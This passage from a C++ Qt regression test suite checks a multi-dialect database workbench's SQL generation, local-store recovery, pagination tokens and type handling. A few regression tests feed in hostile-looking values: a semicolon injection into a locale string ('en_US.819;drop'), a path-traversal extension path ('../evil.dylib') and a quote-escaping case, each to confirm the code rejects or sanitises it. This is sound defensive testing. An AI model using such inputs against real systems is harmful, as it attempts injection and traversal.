        QVERIFY(quesail::kafkaTimestampInWindow(1000LL, win));
        QVERIFY(quesail::kafkaTimestampInWindow(3500LL, win));
        QVERIFY(!quesail::kafkaTimestampInWindow(999LL, win));
        QVERIFY(!quesail::kafkaTimestampInWindow(5001LL, win));
    }

    // AD5 (primary-mirror#16289): Computed / generated column DDL clauses
    {
        QCOMPARE(quesail::formatGeneratedColumnClause(quesail::DatabaseKind::MySQL, QStringLiteral("price * qty"),
                                                      quesail::GeneratedColumnStorage::Virtual),
                 QStringLiteral("GENERATED ALWAYS AS (price * qty) VIRTUAL"));
        QCOMPARE(quesail::formatGeneratedColumnClause(quesail::DatabaseKind::PostgreSQL, QStringLiteral("price * qty"),
                                                      quesail::GeneratedColumnStorage::Virtual),
                 QStringLiteral("GENERATED ALWAYS AS (price * qty) STORED"));
        QCOMPARE(quesail::formatGeneratedColumnClause(quesail::DatabaseKind::SQLServer, QStringLiteral("price * qty"),
                                                      quesail::GeneratedColumnStorage::Stored),
                 QStringLiteral("AS (price * qty) PERSISTED"));
    }

    // AD6 (primary-mirror#16277): LocalStore integrity quick check & corrupt-DB quarantine recovery
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString validDb = dir.filePath(QStringLiteral("valid.sqlite"));
        {
            quesail::LocalStore store(validDb);
            store.putDocument(QStringLiteral("cfg"), QByteArrayLiteral("{\"v\":1}"));
        }
        const auto okReport = quesail::checkLocalStoreIntegrity(validDb);
        QVERIFY(okReport.exists);
        QVERIFY(okReport.healthy);

        const QString badDb = dir.filePath(QStringLiteral("broken.sqlite"));
        {
            QFile f(badDb);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("not a valid sqlite database image at all");
            QFile wal(badDb + QStringLiteral("-wal"));
            QVERIFY(wal.open(QIODevice::WriteOnly));
            wal.write("orphan wal");
        }
        const QString moved = quesail::quarantineCorruptLocalStore(badDb, QStringLiteral("teststamp"));
        QVERIFY(!moved.isEmpty());
        QVERIFY(!QFileInfo::exists(badDb));
        QVERIFY(QFileInfo::exists(moved));
        QVERIFY(QFileInfo::exists(badDb + QStringLiteral("-wal.corrupt.teststamp")));
    }

    // AD7 (primary-mirror#16160): Informix / GBase 8s 3-part db:owner.table parser & formatter
    {
        const auto ref = quesail::parseInformixQualifiedRef(QStringLiteral("sales_db:informix.orders"));
        QCOMPARE(ref.database, QStringLiteral("sales_db"));
        QCOMPARE(ref.owner, QStringLiteral("informix"));
        QCOMPARE(ref.object, QStringLiteral("orders"));
        QCOMPARE(quesail::formatInformixQualifiedRef(ref), QStringLiteral("sales_db:informix.orders"));
    }

    // AD8 (primary-mirror#16152): MySQL low-MDL batched columns introspection queries
    {
        const QStringList tables{QStringLiteral("t1"), QStringLiteral("t2"), QStringLiteral("t3"),
                                 QStringLiteral("t4"), QStringLiteral("t5"), QStringLiteral("t2")};
        const QStringList batches = quesail::buildMySqlBatchedColumnsIntrospectionSql(
            QStringLiteral("shop"), tables, 2);
        QCOMPARE(batches.size(), 3);
        QVERIFY(batches.first().contains(QStringLiteral("TABLE_NAME IN ('t1', 't2')")));
        QVERIFY(batches.last().contains(QStringLiteral("TABLE_NAME IN ('t5')")));
    }

    // AD9 (primary-mirror#15818): Revert saved row UPDATE SQL generator
    {
        quesail::TableDefinition schema;
        schema.node.schema = QStringLiteral("public");
        schema.node.object = QStringLiteral("accounts");
        quesail::TableColumn pkCol, balCol, noteCol;
        pkCol.name = QStringLiteral("id"); pkCol.type = QStringLiteral("bigint"); pkCol.primaryKey = 1;
        balCol.name = QStringLiteral("balance"); balCol.type = QStringLiteral("integer");
        noteCol.name = QStringLiteral("note"); noteCol.type = QStringLiteral("text");
        schema.columns << pkCol << balCol << noteCol;

        quesail::DataRowChange saved;
        saved.state = quesail::DataRowState::Modified;
        saved.original = {QVariant(10), QVariant(500), QVariant(QStringLiteral("init"))};
        saved.values = {QVariant(10), QVariant(999), QVariant(QStringLiteral("edited"))};
        saved.touched = {1, 2};

        const QString revertSql = quesail::buildRevertRowUpdateSql(quesail::DatabaseKind::PostgreSQL, schema, saved);
        QCOMPARE(revertSql, QStringLiteral("UPDATE \"public\".\"accounts\" SET \"balance\" = 500, \"note\" = 'init' WHERE \"id\" = 10"));
    }

    // AD10 (primary-mirror#16138): Default charset & collation resolver by engine version
    {
        const auto m8 = quesail::defaultCharsetAndCollationForVersion(
            quesail::DatabaseKind::MySQL, quesail::DatabaseVersion::MySQL8_0);
        QCOMPARE(m8.charset, QStringLiteral("utf8mb4"));
        QCOMPARE(m8.collation, QStringLiteral("utf8mb4_0900_ai_ci"));

        const auto m57 = quesail::defaultCharsetAndCollationForVersion(
            quesail::DatabaseKind::MySQL, quesail::DatabaseVersion::MySQL5_7);
        QCOMPARE(m57.collation, QStringLiteral("utf8mb4_general_ci"));

        const auto pg = quesail::defaultCharsetAndCollationForVersion(quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(pg.charset, QStringLiteral("UTF8"));
    }
}

void WorkbenchRegressionTest::testSprintADBugFixesAndRegressions() {
    // AD4 & AD6 & AD9 regressions
    {
        QString err;
        QVERIFY(!quesail::validateKafkaTimeWindow({5000LL, 1000LL}, &err));
        QVERIFY(!err.isEmpty());
        QVERIFY(!quesail::validateKafkaTimeWindow({-5LL, 100LL}, &err));

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString corruptPath = dir.filePath(QStringLiteral("corrupt.sqlite"));
        {
            QFile f(corruptPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("garbage bytes not sqlite");
        }
        const auto badReport = quesail::checkLocalStoreIntegrity(corruptPath);
        QVERIFY(badReport.exists);
        QVERIFY(!badReport.healthy);

        quesail::TableDefinition noPkSchema;
        noPkSchema.node.object = QStringLiteral("logs");
        quesail::TableColumn c1;
        c1.name = QStringLiteral("msg"); c1.type = QStringLiteral("text");
        noPkSchema.columns << c1;
        quesail::DataRowChange chg;
        chg.state = quesail::DataRowState::Modified;
        chg.original = {QStringLiteral("old")};
        chg.values = {QStringLiteral("new")};
        chg.touched = {0};
        QVERIFY(quesail::buildRevertRowUpdateSql(quesail::DatabaseKind::MySQL, noPkSchema, chg).isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintAEFeatures() {
    // AE1: Select latest ReleaseManifest per UpdateChannel
    {
        quesail::ReleaseManifest m1;
        m1.version = QStringLiteral("0.58.9");
        m1.channel = quesail::UpdateChannel::Stable;
        quesail::ReleaseManifest m2;
        m2.version = QStringLiteral("0.59.10");
        m2.channel = quesail::UpdateChannel::Stable;
        quesail::ReleaseManifest m3;
        m3.version = QStringLiteral("0.60.0-beta.1");
        m3.channel = quesail::UpdateChannel::Beta;
        const auto latestStable = quesail::selectLatestReleaseManifest({m1, m2, m3}, quesail::UpdateChannel::Stable);
        QVERIFY(latestStable.has_value());
        QCOMPARE(latestStable->version, QStringLiteral("0.59.10"));
        const auto latestBeta = quesail::selectLatestReleaseManifest({m1, m2, m3}, quesail::UpdateChannel::Beta);
        QVERIFY(latestBeta.has_value());
        QCOMPARE(latestBeta->version, QStringLiteral("0.60.0-beta.1"));
    }

    // AE2: Auto-increment / sequence current value query SQL across dialects
    {
        quesail::CatalogNode mysqlNode;
        mysqlNode.database = QStringLiteral("app_db");
        mysqlNode.object = QStringLiteral("orders");
        const QString mySql = quesail::autoIncrementValueQuerySql(quesail::DatabaseKind::MySQL, mysqlNode);
        QVERIFY(mySql.contains(QStringLiteral("information_schema.TABLES")));
        QVERIFY(mySql.contains(QStringLiteral("'app_db'")));
        QVERIFY(mySql.contains(QStringLiteral("'orders'")));

        quesail::CatalogNode pgNode;
        pgNode.schema = QStringLiteral("billing");
        pgNode.object = QStringLiteral("invoices");
        const QString pgSql = quesail::autoIncrementValueQuerySql(quesail::DatabaseKind::PostgreSQL, pgNode);
        QVERIFY(pgSql.contains(QStringLiteral("pg_get_serial_sequence('billing.invoices'")));

        QCOMPARE(quesail::autoIncrementValueQuerySql(quesail::DatabaseKind::SQLite, mysqlNode),
                 QStringLiteral("SELECT seq FROM sqlite_sequence WHERE name = 'orders'"));
    }

    // AE3: Filtered table export subset including FK parents/children in safe topological order
    {
        quesail::TableDefinition users;
        users.node.object = QStringLiteral("users");
        quesail::TableDefinition orders;
        orders.node.object = QStringLiteral("orders");
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.referenceTable = QStringLiteral("users");
        orders.objects << fk;
        quesail::TableDefinition unrelated;
        unrelated.node.object = QStringLiteral("audit_log");

        const QVector<quesail::TableDefinition> all{orders, unrelated, users};
        const auto subset = quesail::selectTablesForExport(all, {QStringLiteral("orders")}, true, false);
        QCOMPARE(subset.orderedIndices.size(), 2);
        QCOMPARE(all.at(subset.orderedIndices.at(0)).node.object, QStringLiteral("users"));
        QCOMPARE(all.at(subset.orderedIndices.at(1)).node.object, QStringLiteral("orders"));
    }

    // AE4: Effective connection pool max sessions cap
    {
        quesail::ConnectionProfile pgProfile;
        pgProfile.driver = quesail::DatabaseKind::PostgreSQL;
        pgProfile.advanced.maxSessions = 0;
        QCOMPARE(quesail::effectiveConnectionMaxSessions(pgProfile), 8);
        pgProfile.advanced.maxSessions = 16;
        QCOMPARE(quesail::effectiveConnectionMaxSessions(pgProfile, 32), 16);

        quesail::ConnectionProfile sqliteProfile;
        sqliteProfile.driver = quesail::DatabaseKind::SQLite;
        sqliteProfile.advanced.maxSessions = 12;
        QCOMPARE(quesail::effectiveConnectionMaxSessions(sqliteProfile), 1);
    }

    // AE5: HTTP tunnel timeout bounded in milliseconds
    {
        quesail::ConnectionProfile httpProfile;
        httpProfile.advanced.readTimeout = 0;
        QCOMPARE(quesail::effectiveHttpTunnelTimeoutMs(httpProfile), 300000);
        httpProfile.advanced.readTimeout = 45;
        QCOMPARE(quesail::effectiveHttpTunnelTimeoutMs(httpProfile), 45000);
    }

    // AE6: Multi-result concise tab title formatting
    {
        quesail::QueryResult res;
        res.columns << QStringLiteral("id") << QStringLiteral("name");
        res.rows << QVector<QVariant>{1, QStringLiteral("a")} << QVector<QVariant>{2, QStringLiteral("b")};
        res.title = QStringLiteral("users");
        QCOMPARE(quesail::formatMultiResultTabTitle(0, res), QStringLiteral("[1] users (2 rows)"));

        quesail::QueryResult errRes;
        errRes.error = QStringLiteral("syntax error");
        QCOMPARE(quesail::formatMultiResultTabTitle(1, errRes), QStringLiteral("[2] Error"));
    }

    // AE7: PostgreSQL view CREATE OR REPLACE vs DROP+CREATE compatibility
    {
        const auto compatible = quesail::analyzePostgresViewReplacement(
            QStringLiteral("CREATE VIEW v_users AS SELECT id, name FROM users"),
            QStringLiteral("CREATE VIEW v_users AS SELECT id, name, email FROM users"));
        QVERIFY(compatible.compatibleWithCreateOrReplace);
        QVERIFY(!compatible.requiresDropAndRecreate);

        const auto renameBreaking = quesail::analyzePostgresViewReplacement(
            QStringLiteral("CREATE VIEW v_users AS SELECT id, name FROM users"),
            QStringLiteral("CREATE VIEW v_users AS SELECT id, full_name FROM users"));
        QVERIFY(!renameBreaking.compatibleWithCreateOrReplace);
        QVERIFY(renameBreaking.requiresDropAndRecreate);
        QCOMPARE(renameBreaking.removedOrRenamedColumns.size(), 1);
        const auto quoted = quesail::analyzePostgresViewReplacement(
            QStringLiteral("CREATE VIEW v (\"Total\", \"a\"\"b\") AS SELECT x,y FROM t"),
            QStringLiteral("CREATE OR REPLACE VIEW v WITH (security_barrier=true) "
                           "AS SELECT x AS \"Total\", t.\"a\"\"b\" FROM t"));
        QCOMPARE(quoted.existingColumns, QStringList({"Total", "a\"b"}));
        QCOMPARE(quoted.candidateColumns, quoted.existingColumns);
        QVERIFY(quoted.compatibleWithCreateOrReplace);
        const auto changedCase = quesail::analyzePostgresViewReplacement(
            QStringLiteral("CREATE VIEW v AS SELECT id AS \"OrderId\" FROM orders"),
            QStringLiteral("CREATE VIEW v AS SELECT id AS OrderId FROM orders"));
        QVERIFY(changedCase.requiresDropAndRecreate);
    }

    // AE8 & AE9: ResultViewStateSnapshot round-trip & trailing column width helper
    {
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns << QStringLiteral("id") << QStringLiteral("name");
        qr.rows << QVector<QVariant>{2, QStringLiteral("beta")}
                << QVector<QVariant>{1, QStringLiteral("alpha")};
        model.setResult(qr);
        model.setFilter(ResultModel::Filter{1, ResultModel::FilterOperator::Contains, QStringLiteral("alp")});
        model.setSortColumn(0, Qt::AscendingOrder, false);

        QTableView grid;
        grid.setModel(&model);
        grid.setCurrentIndex(model.index(0, 1));

        const auto snap = quesail::ui::captureResultViewState(model, grid);
        QVERIFY(snap.filter.has_value());
        QCOMPARE(snap.sortColumns.size(), 1);
        QCOMPARE(snap.currentColumn, 1);

        ResultModel restoredModel;
        restoredModel.setResult(qr);
        QTableView restoredGrid;
        restoredGrid.setModel(&restoredModel);
        quesail::ui::restoreResultViewState(restoredModel, restoredGrid, snap);
        QVERIFY(restoredModel.filter().has_value());
        QCOMPARE(restoredModel.rowCount(), 1);
        QCOMPARE(restoredModel.sortColumns().size(), 1);
        QCOMPARE(restoredGrid.currentIndex().column(), 1);

        QCOMPARE(quesail::ui::computeTrailingColumnExtraWidth(80, 110, 24, 120), 54);
    }

    // AE10: Qualified preview table name across dialects
    {
        quesail::CatalogNode sqlSrv;
        sqlSrv.schema = QStringLiteral("dbo");
        sqlSrv.object = QStringLiteral("Order Items");
        QCOMPARE(quesail::formatQualifiedPreviewTableName(quesail::DatabaseKind::SQLServer, sqlSrv),
                 QStringLiteral("[dbo].[Order Items]"));

        quesail::CatalogNode pg;
        pg.schema = QStringLiteral("analytics");
        pg.object = QStringLiteral("events");
        QCOMPARE(quesail::formatQualifiedPreviewTableName(quesail::DatabaseKind::PostgreSQL, pg),
                 QStringLiteral("\"analytics\".\"events\""));
    }
}

void WorkbenchRegressionTest::testSprintAEBugFixesAndRegressions() {
    // Regression AE1: Empty manifests / unmatched channel returns nullopt
    {
        quesail::ReleaseManifest stable;
        stable.version = QStringLiteral("1.0.0");
        stable.channel = quesail::UpdateChannel::Stable;
        QVERIFY(!quesail::selectLatestReleaseManifest({stable}, quesail::UpdateChannel::Beta).has_value());
        QVERIFY(!quesail::selectLatestReleaseManifest({}, quesail::UpdateChannel::Stable).has_value());
    }

    // Regression AE2 & AE10: Empty table object yields empty SQL / qualified name
    {
        quesail::CatalogNode emptyNode;
        emptyNode.schema = QStringLiteral("public");
        QVERIFY(quesail::autoIncrementValueQuerySql(quesail::DatabaseKind::MySQL, emptyNode).isEmpty());
        QVERIFY(quesail::formatQualifiedPreviewTableName(quesail::DatabaseKind::PostgreSQL, emptyNode).isEmpty());
    }

    // Regression AE3: Unknown root table returns empty subset cleanly
    {
        quesail::TableDefinition t;
        t.node.object = QStringLiteral("users");
        const auto res = quesail::selectTablesForExport({t}, {QStringLiteral("missing_table")});
        QVERIFY(res.orderedIndices.isEmpty());
    }

    // Regression AE4 & AE5: Oversized caps & negative timeouts clamp safely
    {
        quesail::ConnectionProfile p;
        p.driver = quesail::DatabaseKind::MySQL;
        p.advanced.maxSessions = 9999;
        QCOMPARE(quesail::effectiveConnectionMaxSessions(p, 24), 24);
        p.advanced.readTimeout = 999999;
        QCOMPARE(quesail::effectiveHttpTunnelTimeoutMs(p, 300, 600), 600000);
    }

    // Regression AE6: Very long tab title is truncated inside maxLabelChars
    {
        quesail::QueryResult res;
        res.title = QString(80, QLatin1Char('x'));
        res.columns << QStringLiteral("c");
        const QString title = quesail::formatMultiResultTabTitle(2, res, 24);
        QCOMPARE(title.size(), 24);
        QVERIFY(title.endsWith(QStringLiteral("...")));
    }

    // Regression AE7: Dropping a column in PG view triggers DROP+CREATE warning; SELECT * stays safe
    {
        const auto dropped = quesail::analyzePostgresViewReplacement(
            QStringLiteral("CREATE VIEW v AS SELECT a, b FROM t"),
            QStringLiteral("CREATE VIEW v AS SELECT a FROM t"));
        QVERIFY(!dropped.compatibleWithCreateOrReplace);
        QVERIFY(dropped.requiresDropAndRecreate);

        const auto starView = quesail::analyzePostgresViewReplacement(
            QStringLiteral("CREATE VIEW v AS SELECT * FROM t"),
            QStringLiteral("CREATE VIEW v AS SELECT a FROM t"));
        QVERIFY(starView.compatibleWithCreateOrReplace);
    }

    // Regression AE8 & AE9: Trailing extra width clamps to maxExtra and handles negative inputs
    {
        QCOMPARE(quesail::ui::computeTrailingColumnExtraWidth(10, 500, 24, 120), 120);
        QCOMPARE(quesail::ui::computeTrailingColumnExtraWidth(-5, -10, -1, 50), 0);
    }
}

void WorkbenchRegressionTest::testSprintAFFeatures() {
    // AF1: Oracle sequences catalog query
    {
        QCOMPARE(quesail::oracleSequencesCatalogSql(QString()),
                 QStringLiteral("SELECT sequence_name, min_value, max_value, increment_by, last_number, "
                                "cache_size, cycle_flag, order_flag FROM USER_SEQUENCES ORDER BY sequence_name"));
        const QString allSeq = quesail::oracleSequencesCatalogSql(QStringLiteral("hr'app"));
        QVERIFY(allSeq.contains(QStringLiteral("ALL_SEQUENCES")));
        QVERIFY(allSeq.contains(QStringLiteral("UPPER('hr''app')")));
    }

    // AF2: Doris/StarRocks table sizes catalog SQL & human-size parser
    {
        const QString sql = quesail::dorisTableSizesCatalogSql(QStringLiteral("analytics"));
        QVERIFY(sql.contains(QStringLiteral("information_schema.TABLES")));
        QVERIFY(sql.contains(QStringLiteral("'analytics'")));
        QVERIFY(sql.contains(QStringLiteral("BASE TABLE")));

        const auto mb = quesail::parseDorisTableSizeBytes(QStringLiteral("12.5 MB"));
        QVERIFY(mb.has_value());
        QCOMPARE(*mb, static_cast<qint64>(13107200));
        const auto gb = quesail::parseDorisTableSizeBytes(QStringLiteral("2G"));
        QVERIFY(gb.has_value());
        QCOMPARE(*gb, static_cast<qint64>(2LL * 1024 * 1024 * 1024));
    }

    // AF3: Informix UTF-8 codeset locale properties
    {
        const auto props = quesail::buildInformixLocaleProperties(QStringLiteral("en_US.57372"));
        QVERIFY(props.enableGlu);
        QCOMPARE(props.clientLocale, QStringLiteral("en_US.57372"));
        QCOMPARE(props.newCodeset, QStringLiteral("UTF8,8859-1,819"));
        const QString suffix = quesail::formatInformixLocaleJdbcSuffix(props);
        QVERIFY(suffix.contains(QStringLiteral("DB_LOCALE=en_US.57372")));
        QVERIFY(suffix.contains(QStringLiteral("CLIENT_LOCALE=en_US.57372")));
        QVERIFY(suffix.contains(QStringLiteral("GL_USEGLU=1")));
        QVERIFY(suffix.contains(QStringLiteral("NEWCODESET=UTF8,8859-1,819")));
    }

    // AF4: Data compare sync SQL dialect batch formatting
    {
        const QStringList stmts{
            QStringLiteral("UPDATE t SET v = 1 WHERE id = 1;;"),
            QStringLiteral("DELETE FROM t WHERE id = 2;")
        };
        const QString oracleBatch = quesail::formatDataCompareBatchSql(quesail::DatabaseKind::Oracle, stmts, true);
        QVERIFY(oracleBatch.startsWith(QStringLiteral("BEGIN\n")));
        QVERIFY(oracleBatch.contains(QStringLiteral("UPDATE t SET v = 1 WHERE id = 1;")));
        QVERIFY(!oracleBatch.contains(QStringLiteral(";;")));
        QVERIFY(oracleBatch.endsWith(QStringLiteral("COMMIT;\nEND;")));

        const QString mssqlBatch = quesail::formatDataCompareBatchSql(quesail::DatabaseKind::SQLServer, stmts, true);
        QVERIFY(mssqlBatch.startsWith(QStringLiteral("BEGIN TRANSACTION;")));
        QVERIFY(mssqlBatch.endsWith(QStringLiteral("COMMIT TRANSACTION;")));

        const QString mysqlBatch = quesail::formatDataCompareBatchSql(quesail::DatabaseKind::MySQL, stmts, true);
        QVERIFY(mysqlBatch.startsWith(QStringLiteral("START TRANSACTION;")));
    }

    // AF5: SQLite missing virtual table module diagnosis & extension path check
    {
        const auto hint = quesail::diagnoseSqliteMissingModuleError(
            QStringLiteral("SQL logic error: no such module: vec0"));
        QVERIFY(hint.detected);
        QCOMPARE(hint.moduleName, QStringLiteral("vec0"));
        QCOMPARE(hint.suggestedExtension, QStringLiteral("sqlite-vec"));
        QVERIFY(quesail::validateSqliteExtensionPath(QStringLiteral("/opt/sqlite/vec0.dylib")));
        QVERIFY(quesail::validateSqliteExtensionPath(QStringLiteral("/usr/lib/mod_spatialite.so")));
    }

    // AF6: Opaque query pagination cursor round-trip
    {
        quesail::QueryPaginationCursor cursor;
        cursor.queryFingerprint = QStringLiteral("sha256:abc123");
        cursor.offset = 5000;
        cursor.pageSize = 250;
        cursor.sortKey = QStringLiteral("created_at");
        cursor.lastKeyValue = QStringLiteral("2026-12-14T01:02:03Z");

        const QString token = quesail::encodeQueryPaginationCursor(cursor);
        QVERIFY(token.startsWith(QStringLiteral("qcur_v1_")));
        const auto decoded = quesail::decodeQueryPaginationCursor(token);
        QVERIFY(decoded.has_value());
        QCOMPARE(decoded->queryFingerprint, cursor.queryFingerprint);
        QCOMPARE(decoded->offset, static_cast<qint64>(5000));
        QCOMPARE(decoded->pageSize, 250);
        QCOMPARE(decoded->sortKey, cursor.sortKey);
        QCOMPARE(decoded->lastKeyValue, cursor.lastKeyValue);
    }

    // AF7: Script variable declaration & multi-result inline edit safety guard
    {
        const QString tsql = QStringLiteral("DECLARE @so_num VARCHAR(32) = 'SO100';\nSELECT * FROM orders WHERE so_num = @so_num;");
        QVERIFY(quesail::containsScriptVariableDeclarations(quesail::DatabaseKind::SQLServer, tsql));
        QString reason;
        QVERIFY(!quesail::canInlineEditQueryResult(quesail::DatabaseKind::SQLServer, tsql, 1, &reason));
        QVERIFY(!reason.isEmpty());

        QVERIFY(quesail::canInlineEditQueryResult(
            quesail::DatabaseKind::SQLServer,
            QStringLiteral("SELECT id, name FROM users WHERE status = 'active'"),
            1));
    }

    // AF8: Type-aware grid comparator (handles Oracle high-precision NUMBER strings)
    {
        QCOMPARE(quesail::compareGridSortValues(
                     QVariant(QStringLiteral("10")), QVariant(QStringLiteral("2")), QStringLiteral("NUMBER(18)")),
                 1);
        QCOMPARE(quesail::compareGridSortValues(
                     QVariant(QStringLiteral("999999999999999999999999999991")),
                     QVariant(QStringLiteral("999999999999999999999999999992")),
                     QStringLiteral("NUMBER(38)")),
                 -1);
        QCOMPARE(quesail::compareGridSortValues(
                     QVariant(), QVariant(QStringLiteral("1")), QStringLiteral("NUMBER"), true),
                 1);
        QCOMPARE(quesail::compareGridSortValues(
                     QVariant(), QVariant(QStringLiteral("1")), QStringLiteral("NUMBER"), false),
                 -1);
    }

    // AF9: National varchar type adaptation
    {
        QCOMPARE(quesail::adaptNationalVarcharType(
                     quesail::DatabaseKind::SQLServer, quesail::DatabaseKind::Oracle, QStringLiteral("NVARCHAR(50)")),
                 QStringLiteral("NVARCHAR2(50)"));
        QCOMPARE(quesail::adaptNationalVarcharType(
                     quesail::DatabaseKind::SQLServer, quesail::DatabaseKind::Oracle, QStringLiteral("NVARCHAR(MAX)")),
                 QStringLiteral("NCLOB"));
        QCOMPARE(quesail::adaptNationalVarcharType(
                     quesail::DatabaseKind::Oracle, quesail::DatabaseKind::PostgreSQL, QStringLiteral("NVARCHAR2(120)")),
                 QStringLiteral("VARCHAR(120)"));
    }

    // AF10: Per-table sort order & value-panel word-wrap persistence
    {
        const QString testKey = QStringLiteral("sprint_af_test_connection/public.users");
        const auto cleanup = qScopeGuard([&] { quesail::ui::resetTableViewPreferences(testKey); });
        quesail::ui::TableViewPreferences prefs;
        prefs.sortColumn = 3;
        prefs.sortOrder = Qt::DescendingOrder;
        prefs.valuePanelWordWrap = false;
        quesail::ui::saveTableViewPreferences(testKey, prefs);

        const auto loaded = quesail::ui::loadTableViewPreferences(testKey);
        QCOMPARE(loaded.sortColumn, 3);
        QCOMPARE(loaded.sortOrder, Qt::DescendingOrder);
        QCOMPARE(loaded.valuePanelWordWrap, false);
    }
}

void WorkbenchRegressionTest::testSprintAFBugFixesAndRegressions() {
    // Regression AF1 & AF2: Empty inputs and malformed sizes reject cleanly
    {
        QVERIFY(quesail::oracleSequencesCatalogSql(QStringLiteral("  "), false).isEmpty());
        QVERIFY(quesail::dorisTableSizesCatalogSql(QStringLiteral("   ")).isEmpty());
        QVERIFY(!quesail::parseDorisTableSizeBytes(QStringLiteral("-5 MB")).has_value());
        QVERIFY(!quesail::parseDorisTableSizeBytes(QStringLiteral("12 ZB")).has_value());
    }

    // Regression AF3: Non-UTF-8 Informix locale does not enable GLU unexpectedly
    {
        const auto props = quesail::buildInformixLocaleProperties(QStringLiteral("en_US.819;drop"));
        QVERIFY(!props.enableGlu);
        QVERIFY(!props.dbLocale.contains(QLatin1Char(';')));
    }

    // Regression AF4: Empty statement list returns empty SQL batch
    {
        QVERIFY(quesail::formatDataCompareBatchSql(quesail::DatabaseKind::Oracle, {QString(), QStringLiteral(";")}).isEmpty());
    }

    // Regression AF5: Extension path rejects path traversal and non-library files
    {
        QString reason;
        QVERIFY(!quesail::validateSqliteExtensionPath(QStringLiteral("/opt/plugins/../evil.dylib"), &reason));
        QVERIFY(!reason.isEmpty());
        QVERIFY(!quesail::validateSqliteExtensionPath(QStringLiteral("/tmp/script.sh")));
    }

    // Regression AF6: Malformed/tampered pagination tokens return nullopt
    {
        QVERIFY(!quesail::decodeQueryPaginationCursor(QStringLiteral("bad_token")).has_value());
        QVERIFY(!quesail::decodeQueryPaginationCursor(QStringLiteral("qcur_v1_!!!notbase64!!!")).has_value());
        QVERIFY(!quesail::decodeQueryPaginationCursor(QStringLiteral("qcur_v2_e30")).has_value());
    }

    // Regression AF7: String literals mentioning DECLARE @x do not trigger script-variable block; multi-result does
    {
        const QString literalOnly = QStringLiteral("SELECT 'DECLARE @x INT' AS note FROM dual;");
        QVERIFY(!quesail::containsScriptVariableDeclarations(quesail::DatabaseKind::SQLServer, literalOnly));
        QVERIFY(quesail::canInlineEditQueryResult(quesail::DatabaseKind::SQLServer, literalOnly, 1));
        QVERIFY(!quesail::canInlineEditQueryResult(quesail::DatabaseKind::SQLServer, literalOnly, 2));
    }

    // Regression AF8 & AF9: Unrelated types stay unchanged and negative numbers sort before positives
    {
        QCOMPARE(quesail::adaptNationalVarcharType(
                     quesail::DatabaseKind::MySQL, quesail::DatabaseKind::Oracle, QStringLiteral("BIGINT")),
                 QStringLiteral("BIGINT"));
        QCOMPARE(quesail::compareGridSortValues(
                     QVariant(QStringLiteral("-10")), QVariant(QStringLiteral("-2")), QStringLiteral("DECIMAL(10,2)")),
                 -1);
    }

    // Regression AF10: Empty key returns defaults cleanly
    {
        const auto def = quesail::ui::loadTableViewPreferences(QStringLiteral("   "));
        QCOMPARE(def.sortColumn, -1);
        QCOMPARE(def.sortOrder, Qt::AscendingOrder);
        QCOMPARE(def.valuePanelWordWrap, true);
    }
}

void WorkbenchRegressionTest::testSprintAGFeatures() {
    // AG1: SQLite safe rebuild temp table name & cleanup SQL
    {
        const QString tempName = quesail::sqliteSafeRebuildTempTableName(
            QStringLiteral("users"), {QStringLiteral("__quesail_rebuild_users_1")});
        QCOMPARE(tempName, QStringLiteral("__quesail_rebuild_users_2"));
        QCOMPARE(quesail::sqliteRebuildCleanupSql(tempName),
                 QStringLiteral("DROP TABLE IF EXISTS \"__quesail_rebuild_users_2\";"));
    }

    // AG2: Fast approximate row count queries across dialects
    {
        quesail::CatalogNode node;
        node.schema = QStringLiteral("app");
        node.object = QStringLiteral("events");

        const auto my = quesail::buildFastRowCountQuerySql(quesail::DatabaseKind::MySQL, node);
        QVERIFY(my.approximate);
        QVERIFY(my.sql.contains(QStringLiteral("information_schema.TABLES")));

        const auto pg = quesail::buildFastRowCountQuerySql(quesail::DatabaseKind::PostgreSQL, node);
        QVERIFY(pg.approximate);
        QVERIFY(pg.sql.contains(QStringLiteral("pg_class")));

        const auto sq = quesail::buildFastRowCountQuerySql(quesail::DatabaseKind::SQLite, node);
        QVERIFY(!sq.approximate);
        QVERIFY(sq.sql.contains(QStringLiteral("COUNT(*)")));
    }

    // AG3: Oracle XMLTYPE / CLOB safe text projection wrapper
    {
        QCOMPARE(quesail::oracleSafeSelectColumnExpr(QStringLiteral("\"PAYLOAD\""), QStringLiteral("XMLTYPE"), 2000),
                 QStringLiteral("SUBSTR(XMLSERIALIZE(CONTENT \"PAYLOAD\" AS CLOB), 1, 2000)"));
        QCOMPARE(quesail::oracleSafeSelectColumnExpr(QStringLiteral("\"NOTES\""), QStringLiteral("CLOB"), 1024),
                 QStringLiteral("DBMS_LOB.SUBSTR(\"NOTES\", 1024, 1)"));
        QCOMPARE(quesail::oracleSafeSelectColumnExpr(QStringLiteral("\"ID\""), QStringLiteral("NUMBER(10)"), 1024),
                 QStringLiteral("\"ID\""));
    }

    // AG4: Agent saved-credential empty-password guard
    {
        quesail::ConnectionProfile saved;
        saved.driver = quesail::DatabaseKind::MySQL;
        saved.savePassword = true;
        saved.password.clear();
        QString reason;
        QVERIFY(!quesail::validateAgentConnectionCredentials(saved, &reason));
        QVERIFY(!reason.isEmpty());

        quesail::ConnectionProfile pwLess = saved;
        pwLess.savePassword = false;
        pwLess.credentialSource = quesail::CredentialSource::Passwordless;
        QVERIFY(quesail::validateAgentConnectionCredentials(pwLess));
    }

    // AG5: MCP query structuredContent envelope
    {
        quesail::QueryResult qr;
        qr.columns << QStringLiteral("id") << QStringLiteral("name");
        qr.columnTypes << QStringLiteral("INT") << QStringLiteral("TEXT");
        qr.rows << QVector<QVariant>{1, QStringLiteral("alpha")}
                << QVector<QVariant>{2, QStringLiteral("beta")}
                << QVector<QVariant>{3, QStringLiteral("gamma")};
        qr.elapsedMs = 17;

        const QJsonObject sc = quesail::buildMcpQueryStructuredContent(
            qr, QStringLiteral("qcur_v1_next"), 2);
        QCOMPARE(sc.value(QStringLiteral("rowCount")).toInt(), 3);
        QCOMPARE(sc.value(QStringLiteral("returnedRows")).toInt(), 2);
        QCOMPARE(sc.value(QStringLiteral("truncated")).toBool(), true);
